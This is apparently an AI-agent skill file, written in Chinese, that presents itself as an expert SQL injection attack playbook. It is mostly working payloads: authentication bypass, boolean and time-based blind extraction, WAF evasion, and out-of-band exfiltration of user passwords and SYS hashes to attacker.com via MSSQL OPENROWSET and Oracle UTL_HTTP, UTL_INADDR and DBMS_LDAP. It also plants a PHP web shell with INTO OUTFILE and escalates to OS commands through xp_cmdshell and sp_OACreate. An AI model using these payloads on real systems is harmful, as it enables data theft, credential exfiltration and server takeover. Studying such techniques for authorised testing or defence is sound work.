---
name: sqli-sql-injection
description: >-
  SQL 注入——输入到达 SQL 查询时用。
category: web
layer: technique
tags: [technique, web, sqli, sql, injection]
---

# 技能：SQL 注入——专家攻击剧本

> **AI 加载指令**：高级 SQLi 技术。假定已掌握 UNION/错误/布尔盲注基础。重点：按数据库分别利用、带外外泄、二阶注入、参数化绕过、过滤规避、升级到 OS。真实 CVE 案例、SMB/DNS 带外、INSERT/UPDATE 注入、框架特有利用（ThinkPHP、Django GIS）加载 [SCENARIOS.md](./SCENARIOS.md)。

## 0. 相关路由
[ghost-bits-cast-attack](../ghost-bits-cast-attack/SKILL.md)——Jackson 的 Java 后端且 SQL 关键字被 WAF 拦截时：`charToHex` 以 `ch & 0xFF` 索引，`丰`（U+4E30）在 `\uXXXX` 转义中解析为 `0`，可偷运 `UNION`/`SELECT`/`1`，WAF 从未看到。

## 1. 快速开始
按需加载 [SCENARIOS.md](./SCENARIOS.md)（LOAD_FILE+UNC SMB带外、KEY/URI注入、INSERT/DELETE/UPDATE差异、ThinkPHP5 `updatexml`、Django GIS `utl_inaddr.get_host_name` CVE、ORDER BY/LIMIT）与 [SQLMAP_ADVANCED.md](./SQLMAP_ADVANCED.md)（tamper链space2comment/between/charencode、`--technique`/`--risk`/`--level`/`--second-url`、`--os-shell`/`--os-pwn`、INSERT/UPDATE/DELETE外泄、GraphQL+SQLi、PostgreSQL美元引用/MSSQL链接服务器/Oracle DBMS_PIPE/DBMS_SCHEDULER）。只确认一个 sink 时先在此验证。

首轮家族：登录/布尔分支 `' or 1=1--`；数值参数 `1 or 1=1`；ORDER BY `1,2,3`→`1 desc--`；可见错误 `'`→针对 DBMS 探测；无输出 基于时间 payload；严格过滤/WAF 多格式或无空白变体。

小巧稳定首轮集合：
```
'
' or 1=1--
' or '1'='1'--
1 or 1=1
') or ('1'='1
'; WAITFOR DELAY '0:0:5'--
' AND SLEEP(5)--
'||(SELECT pg_sleep(5))--
1 AND DBMS_PIPE.RECEIVE_MESSAGE('a',5)
' order by 1--
' union select null--
```

DBMS 路由：`You have an error in your SQL syntax`→MySQL（`SLEEP()`/`@@version`）；`Microsoft OLE DB Provider`→MSSQL（`WAITFOR DELAY`）；`PG::`/`PostgreSQL`→PostgreSQL（`pg_sleep()`）；`ORA-`→Oracle（带外/XML）；SQLite 错误、本地应用→SQLite（布尔/UNION/文件行为）。

## 2. 检测——细微指标
- `'` 与 `''` 页面不同 → 字符串上下文注入点
- 数值 `1` 与 `1-1` 与 `2-1` 返回相同 → 算术表达式被求值
- 条件中 `1=1` 与 `1=2` 结果变化 → 基于布尔的注入
- SELECT 配合 ORDER BY N → 列数枚举（UNION 前置）
- 时间延迟 `'; WAITFOR DELAY '0:0:5'--` → 盲注/基于时间
- `'` 触发 500、`''` 为 200 → 未处理异常=SQLi
- HTTP 响应大小不同 → 布尔盲注指标

所有参数类型都测：URL 查询、POST 主体、JSON 字段、XML 值、HTTP 头（X-Forwarded-For、User-Agent、Referer、Cookie）。

## 3. 数据库指纹识别
```sql
MySQL: VERSION() / @@datadir / @@global.secure_file_priv
MSSQL: @@VERSION (含 "Microsoft SQL Server") / DB_NAME() / USER_NAME()
Oracle: v$version (SELECT banner FROM v$version WHERE ROWNUM=1) / sys.database_name / user
PostgreSQL: version() / current_database() / current_user
```
注入 `'` 读错误消息格式——MySQL 错误与 Oracle/MSSQL 不同。

## 4. 基于 UNION 的数据提取
列数：`ORDER BY 1--` / `ORDER BY 2--` / `ORDER BY N--`（直到报错，列数为 N-1）。列类型（NULL 最安全）：`UNION SELECT NULL,NULL,NULL--` / `UNION SELECT 'a',NULL,NULL--`（找字符串列）。字符串拼接（列只接受 int 时）：MySQL `CONCAT(username,0x3a,password)`；MSSQL `username+'|'+password`；Oracle `username||'|'||password`；PostgreSQL `username||':'||password`。

## 5. 盲注——推断技术
布尔（条件响应差异）：
```
' AND SUBSTRING(username,1,1)='a'--
' AND ASCII(SUBSTRING(username,1,1))>96--
' AND SUBSTR((SELECT username FROM users WHERE rownum=1),1,1)='a'--   -- Oracle
' AND SUBSTRING((SELECT TOP 1 username FROM users),1,1)='a'--   -- MSSQL
```
时间（无响应差异）：
```
'; IF (SUBSTRING(username,1,1)='a') WAITFOR DELAY '0:0:5'--   -- MSSQL（最可靠）
' AND IF(SUBSTRING(username,1,1)='a',SLEEP(5),0)--   -- MySQL
' AND 1=(SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '1' END FROM dual)--   -- Oracle
' AND 1=UTL_HTTP.REQUEST('http://attacker.com/'||(SELECT user FROM dual))--   -- Oracle 无 SLEEP 替代
'; SELECT CASE WHEN (1=1) THEN pg_sleep(5) ELSE pg_sleep(0) END--   -- PostgreSQL
```

## 6. 带外（OOB）数据外泄——关键
盲注无时间/布尔指标，或批量查询无法内联返回数据时使用。
- **MSSQL OpenRowSet**（需 SQLOLEDB、出站 TCP）：
```
'; INSERT INTO OPENROWSET('SQLOLEDB','DRIVER={SQL Server};SERVER=attacker.com,80;UID=sa;PWD=pass','SELECT * FROM foo') VALUES (@@version)--
'; INSERT INTO OPENROWSET('SQLOLEDB','DRIVER={SQL Server};SERVER=attacker.com,80;UID=sa;PWD=pass','SELECT * FROM foo') SELECT TOP 1 username+':'+password FROM users--
```
端口 80/443 绕过防火墙出站限制。
- **Oracle UTL_HTTP**（HTTP GET，数据在 URL 路径）：`'+UTL_HTTP.REQUEST('http://attacker.com/'||(SELECT username FROM all_users WHERE ROWNUM=1))--`（支持代理，可经企业代理外泄）
- **Oracle UTL_INADDR**（DNS 外泄，常绕过 HTTP 限制）：`'+UTL_INADDR.GET_HOST_NAME((SELECT password FROM dba_users WHERE username='SYS')||'.attacker.com')--` → 看到 `HASH_VALUE.attacker.com` DNS 查询
- **Oracle UTL_SMTP / UTL_TCP**：`UTL_SMTP.SENDMAIL(...)`（邮件发送结果）；`UTL_TCP.OPEN_CONNECTION('attacker.com', 80)`（原始 TCP 套接字）
- **MySQL LOAD_FILE 实现 DNS**（Windows + UNC）：`SELECT LOAD_FILE('\\\\attacker.com\\share')`（连接前触发 DNS 查询，需出站 SMB）
- **MySQL INTO OUTFILE**（带内写文件）：`SELECT "<?php system($_GET['c']); ?>" INTO OUTFILE '/var/www/html/shell.php'`（需 FILE 权限、可写 Web 根目录、`secure_file_priv=''`）

## 7. 升级——操作系统命令执行
- **MSSQL xp_cmdshell**（已启用或 sysadmin）：`'; EXEC xp_cmdshell('whoami')--`；若禁用则启用：`'; EXEC sp_configure 'show advanced options',1; RECONFIGURE--` / `'; EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE--`
- **MySQL UDF**：将恶意共享库写入文件系统，然后 `CREATE FUNCTION ... SONAME`
- **Oracle Java 存储过程**：`EXEC dbms_java.grant_permission('SCOTT','SYS:java.io.FilePermission','<<ALL FILES>>','execute');` 然后 Java Runtime 执行 OS 命令

## 8. 二阶注入
用户输入被安全存储（参数化），但之后作为可信数据被检索、未重新净化就拼接进新查询。流程：注册 `admin'--` → 安全插入 users 表 → 密码修改从 session 取用户名构造 `UPDATE users SET password='newpass' WHERE username='admin'--'` → 注释剥离条件，更新 **admin** 密码。任何读取存储数据并用于新查询的功能都是候选点：密码修改、资料更新、管理员操作。

## 9. 参数化查询绕过场景
1. 表名/列名用户控制——参数无法参数化标识符：`"SELECT * FROM " + tableName + " WHERE id = ?"` → 白名单验证
2. 部分参数化：`"SELECT * FROM users WHERE type='" + userType + "' AND id=?"`（userType 未参数化→注入）
3. 动态数量 IN 子句：`SELECT * FROM items WHERE id IN (1, 2, ?)`（只有最后一个被参数化）
4. 二阶注入——从 DB 检索的数据被假定干净，未用参数重用于查询

## 10. 过滤规避 / WAF 绕过
- 注释拆分：`SEL/**/ECT` / `UN/**/ION` / `1 UN/**/ION ALL SEL/**/ECT NULL--`
- 大小写：`UnIoN SeLeCt`；URL 编码：`%55NION`（U）/ `%53ELECT`（S）
- 空白替代：`SELECT/**/username/**/FROM/**/users` / `SELECT%09username%09FROM%09users`（TAB）/ `SELECT%0ausername%0aFROM%0ausers`（换行）/ `SELECT(username)FROM(users)`
- 字符串构造：MySQL `CHAR(117,115,101,114,110,97,109,101)`（'username'）；Oracle `CHR(117)||CHR(115)||CHR(101)||CHR(114)`；MSSQL `CHAR(117)+CHAR(115)+CHAR(101)+CHAR(114)`
- 无逗号：`UNION SELECT * FROM (SELECT 1)a JOIN (SELECT 2)b JOIN (SELECT 3)c`；`SUBSTRING('abc' FROM 1 FOR 1)`；`LIMIT 1 OFFSET 0`
- 多格式(polyglot)：`SLEEP(1)/*' or SLEEP(1) or '" or SLEEP(1) or "*/`
- 路由注入：`1' UNION SELECT 0x(inner_payload_hex)-- -`（内层为另一完整查询的十六进制）；`' UNION SELECT CONCAT(0x222c,(SELECT password FROM users LIMIT 1))--`
- 二阶：`admin'--` → `UPDATE users SET password='new' WHERE username='admin'--'`
- PDO/预编译：`$pdo->query("SELECT * FROM " . $_GET['table']);`；`$pdo->setAttribute(PDO::ATTR_EMULATE_PREPARES, true);`（模拟预编译时堆叠查询仍生效）
- 入口点 Unicode：`U+02BA ʺ（修饰字母双撇号）→ "`、`U+02B9 ʹ（修饰字母撇号）→ '`、`%%2727 → %27 → '`

WAF 绕过矩阵：空格 `SELECT * FROM`→`SELECT/**/*//**/FROM`/`SELECT%0a*%0aFROM`；逗号 `UNION SELECT 1,2,3`→`UNION SELECT * FROM (SELECT 1)a JOIN (SELECT 2)b JOIN (SELECT 3)c`；引号 `'admin'`→`0x61646D696E`/`CHAR(97,100,109,105,110)`；OR/AND `OR 1=1`→`&#124;&#124;1=1`/`&&1=1`/`DIV 0`；`=` `id=1`→`id LIKE 1`/`id REGEXP '^1$'`/`id IN (1)`/`id BETWEEN 1 AND 1`；SELECT→`handler`(MySQL)/`PREPARE`+十六进制或堆叠查询；information_schema→`mysql.innodb_table_stats`/`sys.schema_table_statistics`。

## 11. 数据库元数据提取
- **MySQL**：`SELECT schema_name FROM information_schema.schemata` / `SELECT table_name FROM information_schema.tables WHERE table_schema=database()` / `SELECT column_name FROM information_schema.columns WHERE table_name='users'`
- **MSSQL**：`SELECT name FROM master..sysdatabases` / `SELECT name FROM sysobjects WHERE xtype='U'` / `SELECT name FROM syscolumns WHERE id=OBJECT_ID('users')`
- **Oracle**：`SELECT owner,table_name FROM all_tables` / `SELECT column_name FROM all_tab_columns WHERE table_name='USERS'` / `SELECT username,password FROM dba_users`（需 DBA 权限）
- **PostgreSQL**：`SELECT datname FROM pg_database` / `SELECT tablename FROM pg_tables WHERE schemaname='public'` / `SELECT column_name FROM information_schema.columns WHERE table_name='users'`

## 12. 存储过程滥用
- **MSSQL sp_OAMethod**（COM 自动化）：
```sql
DECLARE @o INT
EXEC sp_OACreate 'wscript.shell', @o OUT
EXEC sp_OAMethod @o, 'run', NULL, 'cmd.exe /c whoami > C:\out.txt'
```
- **Oracle DBMS_LDAP**（出站 LDAP = DNS 外泄）：`SELECT DBMS_LDAP.INIT((SELECT password FROM dba_users WHERE username='SYS')||'.attacker.com',389) FROM dual`

## 13. 快速参考——注入测试字符串
```
'                          -- 破坏字符串上下文
''                         -- 转义引号（测试处理方式）
' OR 1=1--                 -- 认证绕过尝试
' OR 'a'='a               -- 备选认证绕过
; SELECT 1--             -- 语句终止
' UNION SELECT NULL--     -- UNION 测试
' AND 1=1--               -- 布尔真
' AND 1=2--               -- 布尔假（响应不同 → 可注入）
1; WAITFOR DELAY '0:0:3'-- -- MSSQL 时间延迟
1 AND SLEEP(3)--          -- MySQL 时间延迟
1 AND 1=dbms_pipe.receive_message(('a'),3)-- -- Oracle 时间延迟
```
